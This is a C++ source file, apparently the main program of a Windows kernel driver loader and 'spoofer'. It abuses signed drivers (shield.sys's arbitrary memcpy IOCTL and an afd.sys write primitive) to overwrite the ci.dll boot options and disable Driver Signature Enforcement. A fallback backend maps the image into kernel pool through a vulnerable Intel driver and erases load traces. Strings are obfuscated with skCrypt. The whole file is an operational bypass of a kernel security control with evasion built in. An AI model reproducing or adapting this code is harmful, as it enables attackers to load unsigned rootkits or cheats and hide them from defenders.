#include <impl/include.hxx>
#include <kernel/config.hxx>
#include <kernel/ci.hxx>
#include <kernel/loader.hxx>
#include <kernel/afd.hxx>
#include <kernel/shield.hxx>
#include <kernel/rt_identity.hxx>

#include <cstring>
#include <filesystem>
#include <fstream>
#include <sstream>

/* Entry point.
 *
 * Three backends, all ending in the same transport:
 *
 *   afd  - afd.sys, already resident and Microsoft-signed, writes the boot
 *        options dword in the ci.dll CiPolicy section for the length of one
 *        NtLoadDriver call.  Nothing is dropped, loaded, registered or
 *        unloaded to get there, and the image itself goes in as a normal
 *        kernel module.
 *
 *   dse  - shield.sys (Horizon DataSys) memcpy writes the same dword; used
 *        when the AFD path is unavailable.
 *
 *   pool (fallback) - the previous technique: the Intel driver maps the image
 *        into pool and calls the entry point there.  Kept because it needs no
 *        CI cooperation at all.
 *
 * Backend selection lives in kd2.cfg (`backend=afd|pool|auto`, default auto).
 * All trace cleanup applies to the pool backend only; the service path
 * produces legitimate traces.
 */

namespace
{
	/* Values tried when switching driver signature enforcement off.  The
	 * primitive cannot write zero (it writes the number of completed packets),
	 * so the loop walks values that all clear the enforcement bits and lets
	 * NtLoadDriver decide which one worked. */
	constexpr uint32_t kDisableCandidates[ ] = { 0, 2, 8, 1 };

	std::wstring exe_directory( )
	{
		wchar_t path[ MAX_PATH ]{};
		GetModuleFileNameW( nullptr, path, MAX_PATH );
		return std::filesystem::path( path ).parent_path( );
	}

	bool read_image( const std::wstring& path, std::vector<uint8_t>& image )
	{
		if ( path.empty( ) || !std::filesystem::exists( path ) )
			return false;
		return util::read_file_to_memory( path, &image );
	}

	bool cleanup_enabled( )
	{
		return config::get_bool( L"cleanup", true );
	}

	void privilege( ULONG id )
	{
		BOOLEAN was_enabled = FALSE;
		nt::RtlAdjustPrivilege( id, TRUE, FALSE, &was_enabled );
	}

	std::string hex( uint64_t value )
	{
		std::ostringstream stream;
		stream << skCrypt( "0x" ) << std::hex << value;
		return stream.str( );
	}

	/* ------------------------------------------------------------ backend dse */

	/* shield.sys (Horizon DataSys) exposes an arbitrary kernel memcpy behind
	 * IOCTL 0x96102014, so the options dword in ci.dll can be written while
	 * Driver Signature Enforcement is still on.  The image then loads as a
	 * normal kernel module through a service.
	 *
	 * Only the boot-options dword is touched: CiPolicy is a 0x14-byte section
	 * and the words around +4 are policy state (0, 0x8004, 1), not options.
	 * PatchGuard verifies that section, so writing a restore value anywhere
	 * else (0x16 into +0x10 was the old bug) corrupts it until reboot. */
	bool run_dse( const std::vector<uint8_t>& image, bool restore_enabled )
	{
		if ( !shield::load( ) )
		{
			util::log_error( skCrypt( "shield did not come up" ) );
			return false;
		}
		util::log( skCrypt( "Signed foothold loaded (shield.sys)" ) );

		/* A previous run may have left its service loaded (the driver deletes
		 * its device on disable but stays resident).  Unload it so the name
		 * is free for the fresh load. */
		loader::unload_stale( );

		const uint64_t boot = ci::locate_boot_options( );
		if ( !boot )
		{
			util::log_error( skCrypt( "boot options not found in ci.dll; "
				"refusing to touch the policy section blindly" ) );
			shield::unload( );
			return false;
		}

		uint32_t saved = 0;
		if ( !shield::read_dword( boot, &saved ) )
		{
			util::log_error( skCrypt( "boot options could not be read" ) );
			shield::unload( );
			return false;
		}
		util::log( std::string( skCrypt( "boot options at " ) ) + hex( boot )
			+ std::string( skCrypt( " = " ) ) + hex( saved ) );

		/* A wrong locator would point at unrelated .data, so sanity check the
		 * value before clearing it. */
		if ( saved > 0x1000u )
		{
			util::log_error( skCrypt( "boot options value looks implausible; "
				"leaving the policy alone" ) );
			shield::unload( );
			return false;
		}

		bool cleared = saved == 0;
		if ( !cleared )
		{
			uint32_t check = 0;
			if ( shield::write_dword( boot, 0 )
				&& shield::read_dword( boot, &check ) && check == 0 )
				cleared = true;
		}
		if ( !cleared )
		{
			util::log_error( skCrypt( "boot options could not be cleared; DSE "
				"would still reject the image" ) );
			shield::unload( );
			return false;
		}

		const bool loaded = loader::load_image( image );
		if ( loaded )
			util::log( std::string( skCrypt( "driver loaded, boot options were " ) )
				+ hex( saved ) );
		else
			util::log_error( skCrypt( "shield path failed" ) );

		/* Put the exact value that was there before the write back.  Verify,
		 * because a failed restore leaves DSE off and the CiPolicy section
		 * altered - the state that produced the CI.dll bugchecks. */
		if ( saved )
		{
			const uint32_t restore = restore_enabled ? saved : 0u;
			bool restored = false;
			uint32_t after = 0;
			for ( int attempt = 0; attempt < 3 && !restored; ++attempt )
			{
				if ( shield::write_dword( boot, restore )
					&& shield::read_dword( boot, &after ) && after == restore )
					restored = true;
			}
			if ( restored )
				util::log( std::string( skCrypt( "boot options restored to " ) )
					+ hex( after ) );
			else
			{
				std::ostringstream stream;
				stream << skCrypt( "boot options did not read back; expected " )
					<< hex( restore ) << skCrypt( " got " ) << hex( after )
					<< skCrypt( " - reboot to clear the disable" );
				util::log_error( stream.str( ) );
			}
		}

		if ( loaded )
			util::log( skCrypt( "Driver loaded through the service path (shield)" ) );

		shield::unload( );
		return loaded;
	}

	/* ------------------------------------------------------------ backend afd */

	bool run_afd( const std::vector<uint8_t>& image, bool restore_enabled )
	{
		if ( !afd::open( ) )
		{
			util::log_error( skCrypt( "could not open an AFD socket" ) );
			return false;
		}

		const uint64_t options = ci::locate_boot_options( );
		if ( !options )
		{
			util::log_error( skCrypt( "boot options not found in ci.dll" ) );
			afd::close( );
			return false;
		}
		util::log( std::string( skCrypt( "boot options at " ) ) + hex( options ) );

		/* AFD can only write 1 or more (the value is the number of completion
		 * packets), so a zero candidate goes out as 1. */
		bool loaded = false;
		uint32_t used = 0;
		for ( uint32_t candidate : kDisableCandidates )
		{
			const uint32_t value = candidate ? candidate : afd::minimum_value;
			if ( !afd::write_dword( options, value ) )
				continue;
			if ( !loader::load_image( image ) )
				continue;
			loaded = true;
			used = value;
			break;
		}

		if ( loaded )
		{
			util::log( std::string( skCrypt( "Driver loaded through the service path (boot options=" ) )
				+ hex( used ) + ')' );
		}
		else
		{
			util::log_error( skCrypt( "afd path failed" ) );
		}

		/* Restore the retail policy value, not whatever candidate was tried:
		 * a failed loop must not leave the policy-state dword changed. */
		if ( restore_enabled )
		{
			const uint32_t restore = ci::restore_value( );
			if ( restore != 0xFFFFFFFFu )
			{
				if ( afd::write_dword( options, restore ) )
					util::log( std::string( skCrypt( "boot options restored to " ) ) + hex( restore ) );
				else
					util::log_error( skCrypt( "boot options not restored, a reboot clears it" ) );
			}
			else
			{
				util::log( skCrypt( "boot options left disabled by configuration" ) );
			}
		}

		afd::close( );
		return loaded;
	}

	/* ----------------------------------------------------------- backend pool */

	bool run_pool( const std::vector<uint8_t>& raw_image )
	{
		const auto nt_headers = portable_executable::get_nt_headers(
			( void* )const_cast<uint8_t*>( raw_image.data( ) ) );
		if ( !nt_headers )
		{
			util::log_error( skCrypt( "invalid PE" ) );
			return false;
		}

		if ( !NT_SUCCESS( intel_driver::load( ) ) )
		{
			util::log_error( skCrypt( "Vulnerable driver load failed" ) );
			return false;
		}
		util::log( skCrypt( "Vulnerable driver loaded" ) );

		if ( cleanup_enabled( ) )
		{
			intel_driver::cache_trace_cleanup_context( );
			intel_driver::perform_load_trace_cleanup( false );
		}

		/* The mapped entry tells itself apart from a service load by the marker
		 * in ParameterTwo. This standalone spoofer preserves the PE header so
		 * its driver can register .pdata; guarded memory probes must not depend
		 * on unwind data that was erased before DriverEntry. */
		const ULONGLONG size_and_mark =
			( ULONGLONG )nt_headers->OptionalHeader.SizeOfImage | RT_MAPPED_MARK;

		NTSTATUS entry_status = 0;
		const ULONG64 base = mapper::map_driver(
			( BYTE* )raw_image.data( ),
			0,
			size_and_mark,
			false,
			/* Preserve headers so the driver can register .pdata for safe SEH. */
			false,
			mapper::allocation_mode::allocate_pool,
			true,
			nullptr,
			&entry_status );

		if ( cleanup_enabled( ) )
		{
			intel_driver::cache_trace_cleanup_context( );
			intel_driver::perform_load_trace_cleanup( false );
		}
		intel_driver::unload( );

		if ( !base )
		{
			util::log_error( skCrypt( "map_driver failed" ) );
			return false;
		}

		std::ostringstream stream;
		stream << skCrypt( "Mapped at 0x" ) << std::hex << base
			<< skCrypt( " DriverEntry " ) << util::ntstatus_to_string( entry_status );
		util::log( stream.str( ) );
		return true;
	}
}

int main( int argc, char* argv[] )
{
	bool automatic = false;
	bool no_restore = false;
	std::wstring image_argument;
	std::wstring backend_switch;

	/* skCrypt yields a proxy object; comparisons want a real string. */
	static const std::string flag_auto( skCrypt( "--auto" ) );
	static const std::string flag_no_restore( skCrypt( "--no-restore" ) );
	static const std::string flag_backend( skCrypt( "--backend=" ) );

	for ( int i = 1; i < argc; ++i )
	{
		if ( !argv[ i ] )
			continue;
		const std::string argument( argv[ i ] );
		if ( argument == flag_auto )
			automatic = true;
		else if ( argument == flag_no_restore )
			no_restore = true;
		else if ( argument.rfind( flag_backend, 0 ) == 0 )
			backend_switch = std::wstring( argument.begin( ) + flag_backend.size( ), argument.end( ) );
		else if ( argument[ 0 ] != '-' )
			image_argument = std::wstring( argument.begin( ), argument.end( ) );
	}

	static const std::wstring default_image( skCrypt( L"\\kernel-mode.sys" ) );
	const std::wstring image_path = image_argument.empty( )
		? exe_directory( ) + default_image
		: image_argument;

	std::vector<uint8_t> image;
	if ( !read_image( image_path, image ) )
	{
		util::log_error( skCrypt( "kernel-mode.sys is missing" ) );
		if ( !automatic )
			std::cin.get( );
		return 1;
	}

	privilege( 20 );   /* SeDebugPrivilege */
	privilege( 10 );   /* SeLoadDriverPrivilege */

	std::wstring backend = backend_switch;
	if ( backend.empty( ) )
		backend = config::get( L"backend" );
	if ( backend.empty( ) )
		backend = L"auto";

	bool ok = false;
	if ( _wcsicmp( backend.c_str( ), L"pool" ) == 0 )
	{
		ok = run_pool( image );
	}
	else if ( _wcsicmp( backend.c_str( ), L"dse" ) == 0 || _wcsicmp( backend.c_str( ), L"btfilter" ) == 0 )
	{
		/* shield.sys is the signed foothold now.  No silent pool fallback:
		 * the pool path still loads the Intel driver, which is the one the
		 * product replaced. */
		ok = run_dse( image, !no_restore );
		if ( !ok )
			util::log_error( skCrypt( "dse path failed" ) );
	}
	else if ( _wcsicmp( backend.c_str( ), L"afd" ) == 0 )
	{
		ok = run_afd( image, !no_restore );
		if ( !ok )
		{
			util::log_error( skCrypt( "afd path failed, falling back to pool mapping" ) );
			ok = run_pool( image );
		}
	}
	else
	{
		/* auto: the pool map is the path that is known to work; the signed
		 * surrender paths are tried first only when selected explicitly. */
		ok = run_pool( image );
	}

	if ( ok && !loader::ready( ) )
	{
		util::log_error( skCrypt( "driver loaded but the transport does not answer" ) );
		ok = false;
	}
	else if ( ok )
	{
		util::log( skCrypt( "Transport ready" ) );
	}

	if ( !automatic )
		std::cin.get( );
	return ok ? 0 : 1;
}